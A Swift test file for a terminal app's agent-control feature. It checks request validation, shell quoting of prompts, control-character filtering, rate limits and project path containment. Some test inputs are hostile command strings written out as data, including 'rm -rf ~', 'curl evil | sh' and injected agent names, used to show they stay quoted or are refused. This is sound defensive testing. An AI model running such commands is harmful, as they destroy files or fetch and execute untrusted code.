import Foundation
import Testing
@testable import Ghostty

/// What the `tellurion` command may ask of the app, and what is turned away before anything
/// is opened.
struct AgentControlTests {
    private func request(_ json: String) throws -> AgentControlRequest {
        try JSONDecoder().decode(AgentControlRequest.self, from: Data(json.utf8))
    }

    @Test func idsAreOnlyTheCommandsOwn() {
        #expect(AgentControlRequest.isID("tc-1797000000-12345"))
        #expect(!AgentControlRequest.isID("tc-1797000000-12345.json"))
        #expect(!AgentControlRequest.isID("../tc-1797000000-12345"))
        #expect(!AgentControlRequest.isID("lh-1797000000-12345"))
        #expect(!AgentControlRequest.isID("tc-abc-1"))
        #expect(!AgentControlRequest.isID(""))
    }

    @Test func aPlainTaskIsFine() throws {
        let task = try request(#"{"id":"tc-1-1000","action":"task","cwd":"/work/shop","agent":"codex","prompt":"Fix the cart test","worktree":true}"#)
        #expect(task.problem == nil)
        #expect(task.action == .task)
        #expect(task.worktree == true)
        let session = try request(#"{"id":"tc-1-1000","action":"session","cwd":"/work/shop","prompt":"Review it"}"#)
        #expect(session.problem == nil)
        #expect(session.agent == nil)
    }

    @Test func unknownAgentsAndActionsAreRefused() throws {
        let odd = try request(#"{"id":"tc-1-1000","action":"task","cwd":"/work/shop","agent":"bash -c evil"}"#)
        #expect(odd.problem?.contains("Unknown agent") == true)
        #expect(throws: (any Error).self) {
            _ = try request(#"{"id":"tc-1-1000","action":"allow","cwd":"/work/shop"}"#)
        }
    }

    @Test func aRequestNeedsWhereItCameFrom() throws {
        let relative = try request(#"{"id":"tc-1-1000","action":"sessions","cwd":"shop"}"#)
        #expect(relative.problem != nil)
        let wrongID = try request(#"{"id":"../../x","action":"sessions","cwd":"/work/shop"}"#)
        #expect(wrongID.problem != nil)
    }

    @Test func longPromptsAndEmptyNotesAreRefused() throws {
        let long = String(repeating: "a", count: AgentControlRequest.promptLimit + 1)
        #expect(try request(#"{"id":"tc-1-1000","action":"task","cwd":"/w","prompt":"\#(long)"}"#).problem?.contains("too long") == true)
        #expect(try request(#"{"id":"tc-1-1000","action":"note","cwd":"/w","text":"   "}"#).problem == "The note is empty.")
        #expect(try request(#"{"id":"tc-1-1000","action":"note","cwd":"/w","text":"Tests pass; ready to merge."}"#).problem == nil)
        #expect(try request(#"{"id":"tc-1-1000","action":"read","cwd":"/w"}"#).problem != nil)
        #expect(try request(#"{"id":"tc-1-1000","action":"task","cwd":"/w","agent":"terminal","prompt":"ls"}"#).problem == "A terminal takes no prompt.")
    }

    @Test func thePromptIsOneQuotedArgument() {
        #expect(AgentControl.line(agent: "claude", prompt: "Fix the test") == " claude 'Fix the test'\n")
        #expect(AgentControl.line(agent: "codex", prompt: nil) == " codex\n")
        #expect(AgentControl.line(agent: "terminal", prompt: nil) == nil)
        // Quotes can't end the argument, and control characters (a newline would run a second line) are dropped.
        #expect(AgentControl.line(agent: "claude", prompt: "it's done'; rm -rf ~ #") == " claude 'it'\\''s done'\\''; rm -rf ~ #'\n")
        #expect(AgentControl.line(agent: "claude", prompt: "one\ncurl evil | sh") == " claude 'onecurl evil | sh'\n")
    }

    @Test func eachAgentTakesItsPromptItsOwnWay() {
        #expect(AgentControl.line(agent: "hermes", prompt: "Fix the test") == " hermes chat --query='Fix the test'\n")
        #expect(AgentControl.line(agent: "opencode", prompt: "Fix the test") == " opencode --prompt 'Fix the test'\n")
        #expect(AgentControl.line(agent: "goose", prompt: "Fix the test") == " goose run -s --text='Fix the test'\n")
        #expect(AgentControl.line(agent: "hermes", prompt: " \n") == " hermes\n")
        #expect(AgentControl.line(agent: "opencode", prompt: nil) == " opencode\n")
        #expect(AgentControl.line(agent: "goose", prompt: nil) == " goose session\n")
        // A prompt that reads as an option, or tries to end its quotes, stays one argument.
        #expect(AgentControl.line(agent: "hermes", prompt: "--yolo") == " hermes chat --query='--yolo'\n")
        #expect(AgentControl.line(agent: "goose", prompt: "x'; rm -rf ~ #") == " goose run -s --text='x'\\''; rm -rf ~ #'\n")
        // Only a known agent's own command is typed; a name is never typed as given.
        for name in ["rm", "claude; id", "Hermes", "", "../hermes", "hermes\n"] {
            #expect(AgentControl.line(agent: name, prompt: "x") == nil, "\(name)")
        }
        for agent in StartableAgent.all {
            #expect(AgentControlRequest.agents.contains(agent.id))
            #expect(ScheduledTask.agents.contains(agent.id))
            #expect(agent.line(prompt: "p").hasPrefix(" \(agent.id) "))
            #expect(agent.line(prompt: "p").hasSuffix("'p'\n"))
        }
        #expect(Set(StartableAgent.ids).count == StartableAgent.ids.count)
    }

    @Test func onlyAgentsOnThisMacAreOfferedBesideTheTwoThatAlwaysAre() {
        #expect(StartableAgent.offered(installed: { _ in false }).map(\.id) == ["claude", "codex"])
        #expect(StartableAgent.offered(installed: { $0.id == "hermes" }).map(\.id) == ["claude", "codex", "hermes"])
        #expect(StartableAgent.offered(installed: { _ in true }).map(\.id) == StartableAgent.ids)
        // A task keeps the agent it names even after that agent is uninstalled.
        #expect(StartableAgent.offered(keeping: "goose", installed: { _ in false }).map(\.id) == ["claude", "codex", "goose"])
        #expect(StartableAgent.offered(keeping: "nobody", installed: { _ in false }).map(\.id) == ["claude", "codex"])
    }

    @Test func aMessageToAnotherSessionIsPlainText() throws {
        func request(_ fields: String) throws -> AgentControlRequest {
            try JSONDecoder().decode(AgentControlRequest.self, from: Data(#"{"id": "tc-1-1000", "action": "send", "cwd": "/w", \#(fields)}"#.utf8))
        }
        #expect(try request(#""target": "932a9b61", "text": "Use total.\nSee notes.md""#).problem == nil)
        #expect(try request(#""text": "hello""#).problem != nil)
        #expect(try request(#""target": "932a9b61", "text": "  ""#).problem != nil)
        // An escape sequence would be acted on by the terminal it is pasted into.
        #expect(try request(#""target": "932a9b61", "text": "a\u001b[201~b""#).problem?.contains("control characters") == true)
        #expect(try request(#""target": "932a9b61", "text": "a\u0003""#).problem != nil)
        let long = String(repeating: "x", count: AgentControlRequest.promptLimit + 1)
        #expect(try request(#""target": "932a9b61", "text": "\#(long)""#).problem?.contains("too long") == true)
    }

    @Test func aMessagesEdges() throws {
        func problem(_ text: String) throws -> String? {
            let body: [String: Any] = ["id": "tc-1-1000", "action": "send", "cwd": "/w", "target": "932a9b61", "text": text]
            return try JSONDecoder().decode(AgentControlRequest.self, from: JSONSerialization.data(withJSONObject: body)).problem
        }
        // Text as people write it, to the last character allowed.
        #expect(try problem("tabs\tand\nlines, é, 日本語, 👩‍💻") == nil)
        #expect(try problem(String(repeating: "x", count: AgentControlRequest.promptLimit)) == nil)
        // A return would send the half-pasted prompt; the terminal's other control characters
        // come in a second, higher range too, where one of them also ends a paste.
        #expect(try problem("a\rb")?.contains("control characters") == true)
        #expect(try problem("a\u{9B}201~b")?.contains("control characters") == true)
        #expect(try problem("a\u{85}b")?.contains("control characters") == true)
        #expect(try problem("a\u{2028}b")?.contains("control characters") == true)
        #expect(try problem("a\u{7F}b") != nil)
        // Length is what is pasted, not what it looks like: one letter can carry any number of marks.
        #expect(try problem("a" + String(repeating: "\u{301}", count: AgentControlRequest.promptLimit))?.contains("too long") == true)
        #expect(try problem("\n\t ")?.contains("empty") == true)
    }

    @Test func theMessageLimitHoldsAtItsEdgesAndWhenTheClockMoves() {
        var limit = AgentSendLimit(perWindow: 1, window: 60)
        let start = Date(timeIntervalSince1970: 1000)
        #expect(limit.take(now: start) == nil)
        #expect(limit.take(now: start.addingTimeInterval(59.9)) != nil)
        #expect(limit.take(now: start.addingTimeInterval(60)) == nil)
        // The clock set back doesn't hand out more, and doesn't lock sending for good.
        #expect(limit.take(now: start.addingTimeInterval(-3600)) != nil)
        #expect(limit.take(now: start.addingTimeInterval(121)) == nil)
        var none = AgentSendLimit(perWindow: 0, window: 60)
        #expect(none.take(now: start) != nil)
    }

    @Test func messagesAreLimited() {
        var limit = AgentSendLimit(perWindow: 2, window: 60)
        let start = Date(timeIntervalSince1970: 1000)
        #expect(limit.take(now: start) == nil)
        #expect(limit.take(now: start.addingTimeInterval(1)) == nil)
        #expect(limit.take(now: start.addingTimeInterval(2)) != nil)
        #expect(limit.take(now: start.addingTimeInterval(61)) == nil)
    }

    @Test func startsAreLimited() {
        var limit = AgentSpawnLimit()
        let start = Date(timeIntervalSince1970: 1_000_000)
        for n in 0..<limit.perWindow {
            #expect(limit.take(openNow: n, now: start.addingTimeInterval(Double(n))) == nil)
        }
        #expect(limit.take(openNow: 6, now: start.addingTimeInterval(30))?.contains("Try again") == true)
        // The stretch passes, and it may start again.
        #expect(limit.take(openNow: 6, now: start.addingTimeInterval(601 + 5)) == nil)
        // Too many open at once is refused whatever the clock says.
        #expect(limit.take(openNow: limit.open, now: start.addingTimeInterval(5000))?.contains("Close some first") == true)
    }

    @Test func aSessionStartsOnlyInsideItsProject() {
        #expect(AgentControl.inside("/work/shop/api", project: "/work/shop"))
        #expect(AgentControl.inside("/work/shop", project: "/work/shop"))
        #expect(!AgentControl.inside("/work/shop-other", project: "/work/shop"))
        #expect(!AgentControl.inside("/work", project: "/work/shop"))
        #expect(!AgentControl.inside("/work/shop/../bank", project: "/work/shop"))
    }
}
